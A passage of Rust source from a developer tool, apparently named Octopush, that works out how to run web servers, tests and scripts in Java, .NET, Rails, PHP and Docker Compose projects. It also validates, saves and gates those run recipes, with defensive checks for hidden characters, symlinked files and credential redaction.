    if text.replace("\\:", ":").contains('\\') {
        return Err("holds an escape or a continued line, so Octopush can't tell which distribution the wrapper downloads".to_string());
    }
    // Java's whitespace in a properties file: space, tab and form feed.
    let space = |c: char| matches!(c, ' ' | '\t' | '\x0c');
    let urls: Vec<&str> = text
        .lines()
        .map(|line| line.trim_start_matches(space))
        .filter(|line| !line.starts_with(['#', '!']) && !line.is_empty())
        .filter_map(|line| {
            let end = line.find(|c: char| c == '=' || c == ':' || space(c)).unwrap_or(line.len());
            if &line[..end] != "distributionUrl" {
                return None;
            }
            let rest = line[end..].trim_start_matches(space);
            let rest = rest.strip_prefix(['=', ':']).unwrap_or(rest);
            Some(rest.trim_start_matches(space))
        })
        .collect();
    match urls.as_slice() {
        [url] if !url.is_empty() => {
            let url = url.replace("\\:", ":");
            let shown = url.trim_end_matches(space);
            if shown.len() > MAX_WRAPPER_URL || !shown.chars().all(|c| c.is_ascii_graphic()) {
                return Err(format!(
                    "names a distributionUrl Octopush can't show whole (longer than {MAX_WRAPPER_URL} characters, or with a space or a control character), so it can't tell what the wrapper downloads"
                ));
            }
            Ok(shown.to_string())
        }
        [] | [_] => Err("names no distributionUrl, so Octopush can't tell what the wrapper downloads".to_string()),
        _ => Err(format!("names distributionUrl {} times, so Octopush can't tell which distribution the wrapper downloads", urls.len())),
    }
}

/// What a wrapper downloads, for the evidence.
fn wrapper_source(properties: &Path) -> String {
    wrapper_url(properties).map_or_else(|_| "what its wrapper properties name".to_string(), |url| format!("the distribution its wrapper properties name ({url})"))
}

/// A Maven or Gradle project: Spring Boot's dev server when the build
/// names Spring Boot, and the build's tests. The wrapper (`mvnw`,
/// `gradlew`) is preferred when the repo has one: it is the repo's own
/// script, and the recipe says so. Gradle runs with `--no-daemon`, so the
/// build stays this command's own process (inside the conversation's
/// sandbox, and stopped with it) and doesn't join a daemon started elsewhere.
fn jvm_recipes(dir: &Path, rel: &str) -> Vec<Recipe> {
    let mut out = Vec::new();
    let tests = is_dir(&dir.join("src/test"));
    let mut add = |tool: &str, program: &str, boot: Option<&str>, test: &str, built: &str, wrapper: Option<String>| {
        let mut both = Vec::new();
        if let Some(goal) = boot {
            let mut recipe = Recipe::new(RecipeKind::WebDev, format!("Spring Boot ({tool})"), rel)
                .command(format!("{program} {goal}"))
                .because(format!("{built} {} names Spring Boot", place(rel)))
                .because("it gets the workspace's port as SERVER_PORT and 127.0.0.1 as SERVER_ADDRESS, which Spring Boot reads as server.port and server.address");
            recipe.port = Some(WORKSPACE_PORT);
            both.push(recipe);
        }
        if tests {
            both.push(Recipe::new(RecipeKind::Tests, format!("{tool} tests"), rel).command(format!("{program} {test}")).because(format!("{built} and src/test {}", place(rel))));
        }
        for mut recipe in both {
            if let Some(wrapper) = &wrapper {
                recipe.evidence.push(wrapper.clone());
            }
            recipe.evidence.push(format!("{tool} resolves and downloads plugins and dependencies as it runs, and runs the build's own code"));
            out.push(recipe);
        }
    };
    if let Some(pom) = read_small(&dir.join("pom.xml")) {
        let properties = dir.join(".mvn/wrapper/maven-wrapper.properties");
        let wrapped = is_file(&dir.join("mvnw")) && is_file(&properties);
        let wrapper = wrapped.then(|| format!("it runs mvnw, the repo's own script (hashed whole), which downloads {}", wrapper_source(&properties)));
        let boot = pom.contains("spring-boot").then_some("spring-boot:run");
        add("Maven", if wrapped { "./mvnw" } else { "mvn" }, boot, "test", "pom.xml", wrapper);
    }
    let gradle = ["build.gradle", "build.gradle.kts"].iter().find_map(|name| read_small(&dir.join(name)).map(|text| (*name, text)));
    if let Some((name, build)) = gradle {
        let properties = dir.join("gradle/wrapper/gradle-wrapper.properties");
        let wrapped = is_file(&dir.join("gradlew")) && is_file(&properties);
        let wrapper = wrapped.then(|| format!("it runs gradlew, the repo's own script (hashed whole), which downloads {}", wrapper_source(&properties)));
        let boot = build.contains("org.springframework.boot").then_some("--no-daemon bootRun");
        add("Gradle", if wrapped { "./gradlew" } else { "gradle" }, boot, "--no-daemon test", name, wrapper);
    }
    out
}

// ─── .NET ───────────────────────────────────────────────────────────

/// The plain files of `dir` whose name ends in one of `ends`, sorted.
fn files_ending(dir: &Path, ends: &[&str]) -> Vec<String> {
    let mut names: Vec<String> = std::fs::read_dir(dir)
        .map(|entries| {
            entries
                .filter_map(Result::ok)
                .filter(|e| e.file_type().is_ok_and(|t| t.is_file()))
                .filter_map(|e| e.file_name().to_str().map(str::to_string))
                .filter(|n| safe_name(n) && ends.iter().any(|end| n.ends_with(end)))
                .take(50)
                .collect()
        })
        .unwrap_or_default();
    names.sort();
    names
}

/// A .NET folder: its one project (`dotnet run` for an ASP.NET Core app,
/// which listens where `ASPNETCORE_URLS` says, or a console program's
/// `--help`; `dotnet test` for a test project), or its one solution
/// (`dotnet test`, and `dotnet run --project` for its one web project).
/// Never through a launch profile, which adds arguments and variables the
/// line doesn't show. A folder with several is not guessed at.
fn dotnet_recipes(dir: &Path, rel: &str) -> Vec<Recipe> {
    let mut out = Vec::new();
    let projects = files_ending(dir, &[".csproj", ".fsproj"]);
    let solutions = files_ending(dir, &[".sln", ".slnx"]);
    let web = |text: &str| text.contains("Microsoft.NET.Sdk.Web");
    let server = |label: String, command: String, why: String| {
        let mut recipe = Recipe::new(RecipeKind::WebDev, label, rel)
            .command(command)
            .because(why)
            .because("it gets the workspace's port as ASPNETCORE_URLS (http://127.0.0.1 and the port), unless the app sets its own Kestrel endpoints")
            .because("dotnet restores NuGet packages and builds before it runs; launch profiles aren't used");
        recipe.port = Some(WORKSPACE_PORT);
        recipe
    };
    match (projects.as_slice(), solutions.as_slice()) {
        ([project], []) if risky(project).is_none() => {
            let text = read_small(&dir.join(project)).unwrap_or_default();
            let test = text.contains("Microsoft.NET.Test.Sdk") || text.contains("<IsTestProject>true");
            if web(&text) {
                out.push(server(format!("ASP.NET Core: {project}"), "dotnet run --no-launch-profile".to_string(), format!("{project} {} uses the web SDK", place(rel))));
            } else if text.contains("<OutputType>Exe</OutputType>") && !test {
                out.push(
                    Recipe::new(RecipeKind::Cli, format!(".NET program: {project}"), rel)
                        .command("dotnet run --no-launch-profile -- --help")
                        .because(format!("{project} {} builds a program", place(rel)))
                        .because(HELP_EVIDENCE)
                        .because("dotnet restores NuGet packages and builds before it runs"),
                );
            }
            if test {
                out.push(Recipe::new(RecipeKind::Tests, ".NET tests", rel).command("dotnet test").because(format!("{project} {} is a test project", place(rel))));
            }
        }
        ([], [solution]) => {
            let text = read_small(&dir.join(solution)).unwrap_or_default();
            let listed = regex::Regex::new(r#""([^"]+\.(?:cs|fs)proj)""#).ok();
            let mut paths: Vec<String> = listed
                .iter()
                .flat_map(|pattern| pattern.captures_iter(&text))
                .map(|found| found[1].replace('\\', "/"))
                .filter(|path| safe_relative(path) && risky(path).is_none())
                .collect();
            paths.dedup();
            let served: Vec<&String> = paths.iter().filter(|path| read_small(&dir.join(path)).is_some_and(|t| web(&t))).collect();
            if let [path] = served.as_slice() {
                let why = format!("{solution} {} lists one web project: {path}", place(rel));
                out.push(server(format!("ASP.NET Core: {path}"), format!("dotnet run --no-launch-profile --project {path}"), why));
            }
            out.push(Recipe::new(RecipeKind::Tests, ".NET tests", rel).command("dotnet test").because(format!("{solution} {}", place(rel))));
        }
        _ => {}
    }
    out
}

// ─── Rails and PHP ──────────────────────────────────────────────────

/// A Rails app's server: `bin/rails`, the repo's own script, on loopback,
/// on the workspace's port. `bundle install` is its separate setup:
/// Octopush can't tell whether the gems are there without running Ruby.
fn rails_recipe(dir: &Path, rel: &str) -> Option<Recipe> {
    let gemfile = read_small(&dir.join("Gemfile"))?;
    let rails = gemfile.lines().any(|l| {
        let l = l.trim_start();
        l.starts_with("gem \"rails\"") || l.starts_with("gem 'rails'")
    });
    if !rails || !is_file(&dir.join("bin/rails")) {
        return None;
    }
    let mut recipe = Recipe::new(RecipeKind::WebDev, "Rails server", rel)
        .command(format!("bin/rails server -b 127.0.0.1 -p {PORT_PLACEHOLDER}"))
        .because(format!("Gemfile {} names rails, and bin/rails is there", place(rel)))
        .because("it runs bin/rails, the repo's own script (hashed whole), on 127.0.0.1, on the workspace's port")
        .because("it installs the gems first (bundle install), which evaluates the Gemfile");
    recipe.port = Some(WORKSPACE_PORT);
    recipe.setup = Some("bundle install".to_string());
    Some(recipe)
}

/// A PHP site, served by PHP's built-in server on loopback, on the
/// workspace's port: from `public` when its front controller is there,
/// else from the folder's own `index.php`. `composer install` is its
/// separate setup when `composer.json` requires packages and `vendor` is
/// missing.
fn php_recipe(dir: &Path, rel: &str) -> Option<Recipe> {
    let (command, why) = if is_dir(&dir.join("public")) && is_file(&dir.join("public/index.php")) {
        (format!("php -S 127.0.0.1:{PORT_PLACEHOLDER} -t public"), format!("public/index.php {}", place(rel)))
    } else if is_file(&dir.join("index.php")) {
        (format!("php -S 127.0.0.1:{PORT_PLACEHOLDER}"), format!("index.php {}", place(rel)))
    } else {
        return None;
    };
    let mut recipe = Recipe::new(RecipeKind::WebDev, "PHP built-in server", rel)
        .command(command)
        .because(why)
        .because("PHP's own development server runs the project's PHP files on 127.0.0.1, on the workspace's port");
    recipe.port = Some(WORKSPACE_PORT);
    let composer = read_small(&dir.join("composer.json")).and_then(|t| serde_json::from_str::<Value>(&t).ok());
    let requires = composer
        .as_ref()
        .and_then(|c| c.get("require"))
        .and_then(Value::as_object)
        .is_some_and(|r| r.keys().any(|k| k != "php" && !k.starts_with("ext-")));
    if requires && !dir.join("vendor").exists() {
        recipe.setup = Some("composer install".to_string());
        recipe.evidence.push("vendor is missing, so it installs the packages first (composer install), which also runs composer.json's install scripts".to_string());
    }
    Some(recipe)
}

// ─── Docker Compose ─────────────────────────────────────────────────

/// A folder's compose project, as a recipe that names every service and
/// every port it publishes ([`compose::read`]). A file Octopush can't read
/// as Docker does still makes the recipe, which the scope check then
/// withholds with its reason ([`recipe_run`]).
fn compose_recipe(dir: &Path, rel: &str) -> Option<Recipe> {
    if !compose::present(dir) {
        return None;
    }
    let mut recipe = Recipe::new(RecipeKind::WebDev, "Docker Compose", rel).command("docker compose up").because(format!("a compose file {}", place(rel)));
    recipe.port = Some(WORKSPACE_PORT);
    if let Ok(plan) = compose::read(dir) {
        recipe.label = format!("Docker Compose: {}", plan.services.iter().map(|s| s.name.as_str()).collect::<Vec<_>>().join(", "));
        recipe.port = Some(compose::first_port(&plan).map_or(WORKSPACE_PORT, RecipePort::Fixed));
        recipe.evidence.extend(compose::shown(&plan));
        recipe.evidence.push("its containers get the workspace's port as OCTOPUSH_PORT; every port it publishes must be one of the workspace's".to_string());
        recipe.evidence.push("Docker pulls the images it doesn't have and builds what the file says; containers run outside Octopush's sandbox".to_string());
    }
    Some(recipe)
}

// ─── A lone script ──────────────────────────────────────────────────

/// Interpreters a shebang may name, and what runs the script with them.
const INTERPRETERS: &[(&str, &str)] = &[
    ("python3", "python3"),
    ("python", "python3"),
    ("bash", "bash"),
    ("sh", "sh"),
    ("zsh", "zsh"),
    ("node", "node"),
    ("ruby", "ruby"),
    ("perl", "perl"),
    ("bun", "bun"),
];

/// What a shebang line runs a script with: its program (past `env` and its
/// flags), when it is a known interpreter. Pure.
fn shebang_interpreter(line: &str) -> Option<&'static str> {
    let rest = line.strip_prefix("#!")?.trim();
    let mut words = rest.split_whitespace();
    let mut program = words.next()?.rsplit('/').next()?;
    if program == "env" {
        program = words.find(|w| !w.starts_with('-'))?;
    }
    INTERPRETERS.iter().find(|(name, _)| *name == program).map(|(_, run)| *run)
}

/// The folder's one script with a shebang, named but never run: a script's
/// `--help` runs its body, so Octopush can't call it a first look. It is an
/// `unknown` recipe that says to run it by hand.
fn lone_script(dir: &Path, rel: &str) -> Option<Recipe> {
    let mut scripts: Vec<(String, &'static str, String)> = Vec::new();
    for entry in std::fs::read_dir(dir).ok()?.filter_map(Result::ok).take(200) {
        let Some(name) = entry.file_name().to_str().map(str::to_string) else { continue };
        if !safe_name(&name) || !entry.file_type().is_ok_and(|t| t.is_file()) {
            continue;
        }
        let Some(text) = read_small(&entry.path()) else { continue };
        let first = text.lines().next().unwrap_or("");
        if let Some(run) = shebang_interpreter(first) {
            scripts.push((name, run, first.to_string()));
        }
        if scripts.len() > 1 {
            return None;
        }
    }
    let (name, run, line) = scripts.pop()?;
    Some(
        Recipe::new(RecipeKind::Unknown, format!("Script: {name}"), rel)
            .because(format!("{name} {} is the folder's only script with a shebang: {line}", place(rel)))
            .because(format!(
                "A script runs its whole body even when asked for --help, so Octopush doesn't run it: run it yourself in a terminal ({run} {name})"
            )),
    )
}

// ─── Saved recipe ───────────────────────────────────────────────────

/// `.octopush/run.json`: the recipe a workspace runs by default.
///
/// ```json
/// {
///   "version": 1,
///   "kind": "web-dev",
///   "label": "Vite dev server",
///   "command": "npm run dev -- --port $OCTOPUSH_PORT",
///   "cwd": ".",
///   "port": "workspace",
///   "setup": "npm install"
/// }
/// ```
///
/// `kind` is `static`, `web-dev`, `cli` or `tests`. A static site names its
/// page in `target` (relative to `cwd`) instead of a `command`. `cwd` is
/// relative to the workspace root. `port` is `"workspace"` (the workspace's
/// `OCTOPUSH_PORT`) or a number. `setup` runs first, only with the user's
/// yes. Fields this version doesn't know are ignored; a newer `version` isn't read.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct RunFile {
    pub version: u32,
    pub kind: RecipeKind,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub label: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub command: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub target: Option<String>,
    #[serde(default = "dot")]
    pub cwd: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub port: Option<RecipePort>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub setup: Option<String>,
}

impl RunFile {
    pub fn of(recipe: &Recipe) -> Self {
        RunFile {
            version: SCHEMA_VERSION,
            kind: recipe.kind,
            label: recipe.label.clone(),
            command: recipe.command.clone(),
            target: recipe.target.clone(),
            cwd: recipe.cwd.clone(),
            port: recipe.port,
            setup: recipe.setup.clone(),
        }
    }

    pub fn recipe(self) -> Recipe {
        Recipe {
            kind: self.kind,
            label: self.label,
            command: self.command,
            target: self.target,
            cwd: self.cwd,
            port: self.port,
            setup: self.setup,
            evidence: Vec::new(),
            also_runs: Vec::new(),
            runs_project_code: false,
            reads: Vec::new(),
            uses_package_manager: false,
            downloads: Vec::new(),
            print: None,
        }
    }
}

/// A command or setup line a recipe may hold: one line, no control
/// character, within [`MAX_COMMAND`]. Pure.
fn valid_line(line: &str) -> bool {
    !line.trim().is_empty() && line.len() <= MAX_COMMAND && !line.chars().any(char::is_control)
}

/// Why a recipe's text can't be shown as what runs: a non-breaking space,
/// a bidirectional mark, an invisible letter or another character that
/// makes the line on screen differ from the line bash reads
/// (`workspace_setup::hides_characters`, the setup script's rule). Pure.
fn hidden_text(field: &str, text: &str) -> Option<String> {
    crate::workspace_setup::hides_characters(text).then(|| {
        format!(
            "The recipe's {field} holds a character that can hide what runs (a non-breaking space, a bidirectional mark or an invisible letter), so it isn't run. Rewrite it in plain text."
        )
    })
}

/// Why `recipe` can't be saved or run, or `Ok`. Its folder is `.` or a
/// relative path of plain names (no `..`, nothing hidden), a static site
/// names an HTML page the same way, and a command is one plain line. Pure.
pub fn validate(recipe: &Recipe) -> Result<(), String> {
    for (field, text) in [("label", Some(recipe.label.as_str())), ("command", recipe.command.as_deref()), ("setup", recipe.setup.as_deref())] {
        if let Some(why) = text.and_then(|t| hidden_text(field, t)) {
            return Err(why);
        }
    }
    if recipe.cwd != "." && !safe_relative(&recipe.cwd) {
        return Err("The recipe's folder must be inside the workspace: a relative path of plain names, with no .. and nothing hidden.".to_string());
    }
    let one_line = |field: &Option<String>| field.as_deref().is_none_or(valid_line);
    if !one_line(&recipe.setup) {
        return Err(format!("The recipe's setup must be one line of at most {MAX_COMMAND} characters."));
    }
    match recipe.kind {
        RecipeKind::Unknown => Err("There is nothing to run: Octopush couldn't tell what this workspace builds.".to_string()),
        RecipeKind::Static => {
            let target = recipe.target.as_deref().unwrap_or("");
            if !safe_relative(target) || !(target.ends_with(".html") || target.ends_with(".htm")) {
                return Err("A static recipe names its page as a relative .html path inside its folder.".to_string());
            }
            if recipe.setup.is_some() {
                return Err("A static recipe has no setup: it serves files as they are.".to_string());
            }
            Ok(())
        }
        RecipeKind::WebDev | RecipeKind::Cli | RecipeKind::Tests => {
            if recipe.command.as_deref().is_none_or(|c| !valid_line(c)) {
                return Err(format!("The recipe's command must be one line of at most {MAX_COMMAND} characters."));
            }
            Ok(())
        }
    }
}

/// The workspace's saved recipe: `None` when there is no `.octopush/run.json`,
/// an error when it can't be read or is invalid. Only a plain file is read,
/// never a link.
pub fn load_saved(root: &Path) -> Result<Option<Recipe>, String> {
    if std::fs::symlink_metadata(root.join(".octopush")).is_ok_and(|m| !m.file_type().is_dir()) {
        return Err(".octopush in this workspace is not a plain folder, so it isn't read.".to_string());
    }
    let path = root.join(RUN_FILE);
    let meta = match std::fs::symlink_metadata(&path) {
        Ok(m) => m,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
        Err(e) => return Err(format!("{RUN_FILE} can't be read: {e}")),
    };
    if !meta.file_type().is_file() {
        return Err(format!("{RUN_FILE} is not a plain file, so it isn't read."));
    }
    if meta.len() > 64 * 1024 {
        return Err(format!("{RUN_FILE} is larger than 64 KB, so it isn't read."));
    }
    let text = std::fs::read_to_string(&path).map_err(|e| format!("{RUN_FILE} can't be read: {e}"))?;
    let raw: Value = serde_json::from_str(&text).map_err(|e| format!("{RUN_FILE} isn't valid JSON: {e}"))?;
    let version = raw.get("version").and_then(Value::as_u64).unwrap_or(0);
    if version != u64::from(SCHEMA_VERSION) {
        return Err(format!("{RUN_FILE} has version {version}; this Octopush reads version {SCHEMA_VERSION}."));
    }
    let file: RunFile = serde_json::from_value(raw).map_err(|e| format!("{RUN_FILE} doesn't hold a recipe: {e}"))?;
    let recipe = file.recipe();
    validate(&recipe).map_err(|e| format!("{RUN_FILE}: {e}"))?;
    Ok(Some(recipe))
}

/// Save `recipe` as the workspace's `.octopush/run.json`, written whole
/// (a temporary file, then a rename). Neither `.octopush` nor the file may
/// be a link.
pub fn save(root: &Path, recipe: &Recipe) -> Result<(), String> {
    validate(recipe)?;
    let dir = root.join(".octopush");
    match std::fs::symlink_metadata(&dir) {
        Ok(m) if !m.file_type().is_dir() => return Err(".octopush in this workspace is not a plain folder, so nothing is written there.".to_string()),
        Ok(_) => {}
        Err(_) => std::fs::create_dir(&dir).map_err(|e| format!("Couldn't make .octopush: {e}"))?,
    }
    let path = root.join(RUN_FILE);
    if std::fs::symlink_metadata(&path).is_ok_and(|m| !m.file_type().is_file()) {
        return Err(format!("{RUN_FILE} is not a plain file, so it isn't replaced."));
    }
    let mut text = serde_json::to_string_pretty(&RunFile::of(recipe)).map_err(|e| e.to_string())?;
    text.push('\n');
    let tmp = dir.join(format!(".run.json.{}.tmp", std::process::id()));
    std::fs::write(&tmp, text).map_err(|e| format!("Couldn't write {RUN_FILE}: {e}"))?;
    std::fs::rename(&tmp, &path).map_err(|e| {
        let _ = std::fs::remove_file(&tmp);
        format!("Couldn't write {RUN_FILE}: {e}")
    })
}

// ─── Running ────────────────────────────────────────────────────────

/// `text` with [`PORT_PLACEHOLDER`] (and `${OCTOPUSH_PORT}`) replaced by
/// `port`; a longer name that starts the same is left alone. Pure.
pub fn with_port(text: &str, port: Option<u16>) -> String {
    let Some(port) = port else { return text.to_string() };
    let number = port.to_string();
    let text = text.replace("${OCTOPUSH_PORT}", &number);
    let mut out = String::with_capacity(text.len());
    let mut rest = text.as_str();
    while let Some(at) = rest.find(PORT_PLACEHOLDER) {
        out.push_str(&rest[..at]);
        let after = &rest[at + PORT_PLACEHOLDER.len()..];
        if after.chars().next().is_some_and(|c| c.is_ascii_alphanumeric() || c == '_') {
            out.push_str(PORT_PLACEHOLDER);
        } else {
            out.push_str(&number);
        }
        rest = after;
    }
    out.push_str(rest);
    out
}

/// The line a recipe runs: its setup first when it has one, then its
/// command, with its port in place. `in_folder` starts it with `cd <cwd>`
/// for a path that runs it from the workspace root. Pure.
pub fn command_line(recipe: &Recipe, port: Option<u16>, in_folder: bool) -> Option<String> {
    let command = recipe.command.as_deref().map(str::trim).filter(|c| !c.is_empty())?;
    let mut line = match recipe.setup.as_deref().map(str::trim).filter(|s| !s.is_empty()) {
        Some(setup) => format!("{setup} && {command}"),
        None => command.to_string(),
    };
    if in_folder && recipe.cwd != "." {
        line = format!("cd {} && {line}", recipe.cwd);
    }
    Some(with_port(&line, port))
}

/// The folder `recipe` runs in or serves.
pub fn folder(root: &Path, recipe: &Recipe) -> PathBuf {
    if recipe.cwd == "." {
        root.to_path_buf()
    } else {
        root.join(&recipe.cwd)
    }
}

/// What a recipe's command never does.
const NO_SHIPPING: &str = "Not run: this command would commit, push or open a pull request, and a run recipe never does.";

/// What a recipe's command meets before it runs, as an agent's
/// `run_command` does: the conversation's mode (`permissions::decide`, with
/// `keep_running` for a dev server, so Plan only refuses it and Ask first
/// holds it), the mission's sandbox and ship-nothing rules, then the secret
/// guard and the command check. Where the agent would get a card, a recipe
/// is refused instead, except for Ask first's own card: the dialog already
/// showed the command, and the user's yes there is the yes Ask first asks
/// for. The command's paths are checked by `exec`, on a blocking thread.
/// Pure.
pub fn gate(command: &str, background: bool, posture: &Posture, mission_roots: Option<&[String]>) -> Result<(), String> {
    let input = serde_json::json!({ "command": command, "keep_running": background });
    let read_only = std::collections::HashSet::new();
    let exec_roots = crate::permissions::exec_roots(posture.mode, mission_roots);
    let ctx = PolicyCtx {
        exec_roots: exec_roots.as_deref(),
        mcp_read_only: &read_only,
        delegate_writes: false,
        forced: crate::permissions::forced(mission_roots),
        ships_nothing: posture.ships_nothing,
    };
    if let Decision::Deny { message } = crate::permissions::decide(posture.mode, &ToolCall { name: "run_command", input: &input }, &ctx) {
        return Err(message);
    }
    if crate::secret_scan::shell_plan(command).is_some() {
        return Err(NO_SHIPPING.to_string());
    }
    if let Some(reason) = crate::chat_engine::dangerous_command(command) {
        return Err(format!(
            "Not run: the command check flags it ({reason}). A run recipe never starts a command the check flags; run it yourself in a terminal if you mean it."
        ));
    }
    Ok(())
}

/// The mode, sandbox and ship-nothing posture a recipe runs under, as the
/// dialog shows it.
#[derive(Clone, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PostureView {
    pub mode: String,
    pub sandboxed: bool,
    pub ships_nothing: bool,
}

impl PostureView {
    pub fn of(posture: &Posture) -> Self {
        PostureView { mode: posture.mode.label().to_string(), sandboxed: posture.sandboxed, ships_nothing: posture.ships_nothing }
    }
}

/// A preview being served, as the dialog shows it.
#[derive(Clone, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PreviewView {
    pub url: String,
    pub port: u16,
}

/// The key under which the app keeps `workspace_id`'s chosen recipe's
/// fingerprint ([`fingerprint`]).
pub fn confirmed_key(workspace_id: &str) -> String {
    format!("{CONFIRMED_KEY_PREFIX}{workspace_id}")
}

/// The key under which the app keeps when `workspace_id`'s recipe was chosen.
pub fn kept_at_key(workspace_id: &str) -> String {
    format!("{KEPT_AT_KEY_PREFIX}{workspace_id}")
}

/// The recipe a workspace keeps as saved, by the test [`report`] applies:
/// its `run.json` read, the app's confirmation matching what it runs now,
/// and everything it runs resolved. `None` otherwise. Reads, runs nothing.
pub fn kept(root: &Path, confirmed: Option<&str>) -> Option<Recipe> {
    let confirmed: Confirmation = serde_json::from_str(confirmed?).ok()?;
    let recipe = load_saved(root).ok()??;
    let matches = confirmation(root, &recipe).print == confirmed.print;
    (matches && recipe_run(root, &recipe).resolved()).then_some(recipe)
}

/// Package-manager files that change what a line runs.
const PM_CONFIGS: &[&str] = &[".npmrc", ".yarnrc.yml", ".yarnrc", ".pnpmfile.cjs", ".pnpmfile.mjs", "pnpm-workspace.yaml", "bunfig.toml"];
/// Lockfiles: which one is there picks the package manager and what it installs.
const LOCKFILES: &[&str] = &["package-lock.json", "npm-shrinkwrap.json", "pnpm-lock.yaml", "yarn.lock", "bun.lockb", "bun.lock"];
/// The most lines of one settings file that are shown and kept.
const MAX_CONFIG_LINES: usize = 200;

/// A file's digest for a snapshot: the start of its SHA-256, `missing`, or
/// `a link, not read`.
fn file_digest(path: &Path) -> String {
    match std::fs::symlink_metadata(path) {
        Ok(m) if m.file_type().is_file() => match read_plain(path, None) {
            Some(bytes) => short_digest(&bytes),
            None => "unreadable".to_string(),
        },
        Ok(m) if m.file_type().is_symlink() => "a link, not read".to_string(),
        Ok(_) => "not a regular file, not read".to_string(),
        Err(_) => "missing".to_string(),
    }
}

/// The start of the SHA-256 of `bytes`, as hex. Pure.
fn short_digest(bytes: &[u8]) -> String {
    use sha2::{Digest, Sha256};
    Sha256::digest(bytes).iter().take(8).map(|b| format!("{b:02x}")).collect()
}

/// The `package.json` fields that say what `npm install` and the like
/// install: a change to one is a dependency change.
const DEPENDENCY_KEYS: &[&str] = &[
    "dependencies",
    "devDependencies",
    "optionalDependencies",
    "peerDependencies",
    "bundleDependencies",
    "bundledDependencies",
    "overrides",
    "resolutions",
    "pnpm",
];

/// Every folder whose files decide what `recipe`'s package-manager calls
/// do, as (folder, its path from the root with a trailing `/`): each folder
/// from the root down to the recipe's ([`config_dirs`]), then, when it
/// fails closed, the folder of every other `package.json` it shows
/// ([`ScriptRun::packages`]). Pure but for joining paths.
pub fn scope_dirs(root: &Path, recipe: &Recipe, run: &ScriptRun) -> Vec<(PathBuf, String)> {
    let mut dirs = config_dirs(root, recipe);
    for path in &run.packages {
        let at = path.strip_suffix("package.json").unwrap_or(path.as_str()).to_string();
        if !dirs.iter().any(|(_, a)| *a == at) {
            dirs.push((root.join(&at), at));
        }
    }
    dirs
}

/// Every file a package manager reads in a folder in scope: `package.json`,
/// its settings and hook files, and the lockfiles.
fn scope_file_names() -> impl Iterator<Item = &'static str> {
    let names = ["package.json"].into_iter().chain(PM_SETTINGS.iter().copied()).chain(PM_HOOK_FILES.iter().copied());
    let names = names.chain(PM_CONFIGS.iter().copied()).chain(LOCKFILES.iter().copied());
    let mut seen = Vec::new();
    names.filter(move |n| {
        let new = !seen.contains(n);
        seen.push(*n);
        new
    })
}

/// What in `dirs` a package manager would read while Octopush can't show,
/// check or hash it, one line each, for every recipe whatever its command:
/// a folder below the root that is a link or not a folder; any of
/// [`scope_file_names`] there that is a link or not a regular file; a
/// `package.json` too large or not JSON. npm follows the link; Octopush
/// reads with `O_NOFOLLOW` and fails closed instead. Reads, runs nothing.
fn odd_files(dirs: &[(PathBuf, String)]) -> Vec<String> {
    let mut found = Vec::new();
    for (dir, at) in dirs {
        if !at.is_empty() {
            if let Some(why) = not_plain(dir, false) {
                found.push(format!("{} {why}", at.trim_end_matches('/')));
                continue;
            }
        }
        for name in scope_file_names() {
            let path = dir.join(name);
            if let Some(why) = not_plain(&path, true) {
                found.push(format!("{at}{name} {why}"));
            } else if name == "package.json" && path.exists() && package_in(dir).is_none() {
                found.push(format!("{at}package.json is too large or not JSON, so its scripts can't be shown"));
            }
        }
    }
    found
}

/// The files in `dirs` whose text holds a character that can hide what it
/// says (`workspace_setup::hides_characters`: a non-breaking space, a
/// bidirectional mark, an invisible letter), one line each: a
/// `package.json` with such a script name or body, a settings or hook file
/// with one anywhere. Lockfiles are bound by digest, never shown. Reads,
/// runs nothing.
fn hidden_in_scope(dirs: &[(PathBuf, String)]) -> Vec<String> {
    use crate::workspace_setup::hides_characters;
    let mut found = Vec::new();
    for (dir, at) in dirs {
        let scripts = package_in(dir).and_then(|p| p.get("scripts").and_then(Value::as_object).cloned());
        if scripts.is_some_and(|m| m.iter().any(|(k, v)| hides_characters(k) || v.as_str().is_some_and(hides_characters))) {
            found.push(format!("{at}package.json has a script that holds a character that can hide what runs"));
        }
        for name in scope_file_names().filter(|n| *n != "package.json" && !LOCKFILES.contains(n) && !HASHED_ONLY.contains(n)) {
            if read_small(&dir.join(name)).is_some_and(|text| hides_characters(&text)) {
                found.push(format!("{at}{name} holds a character that can hide what it says"));
            }
        }
    }
    found
}

/// A `package.json` as lines a confirmation is bound to: a digest of its
/// whole content (any byte changed is a change), then, to show what
/// changed, a digest of each field (a dependency field as
/// `package.json devDependencies: dependencies as of 1a2b…`) and each
/// script's body. Nothing for a folder without one. Reads, runs nothing.
fn package_lines(dir: &Path, at: &str) -> Vec<String> {
    let path = dir.join("package.json");
    if std::fs::symlink_metadata(&path).is_err() {
        return Vec::new();
    }
    let mut lines = vec![format!("{at}package.json: {}", file_digest(&path))];
    let Some(pkg) = package_in(dir) else { return lines };
    let Some(fields) = pkg.as_object() else { return lines };
    for (key, value) in fields {
        if key == "scripts" {
            continue;
        }
        let digest = short_digest(value.to_string().as_bytes());
        lines.push(if DEPENDENCY_KEYS.contains(&key.as_str()) {
            format!("{at}package.json {key}{DEPENDENCIES}{digest}")
        } else {
            format!("{at}package.json field \"{key}\": {digest}")
        });
    }
    if let Some(scripts) = fields.get("scripts").and_then(Value::as_object) {
        lines.extend(scripts.iter().map(|(name, body)| format!("{at}package.json \"{name}\": {}", body.as_str().unwrap_or("(not text)"))));
    }
    lines
}

/// A settings line as it may be shown and kept: a value under a name that
/// says it is a credential (`_authToken`, `npmAuthToken`, `password`…) is
/// replaced whole, and the rest goes through the secret guard's redaction.
fn config_line(line: &str) -> String {
    const NAMES: &[&str] = &["auth", "token", "password", "passwd", "_pass", "secret", "credential", "key"];
    let line = line.trim_end();
    let at = line.find('=').or_else(|| line.find(": ")).or_else(|| line.strip_suffix(':').map(str::len));
    if let Some(at) = at {
        let name = line[..at].to_ascii_lowercase();
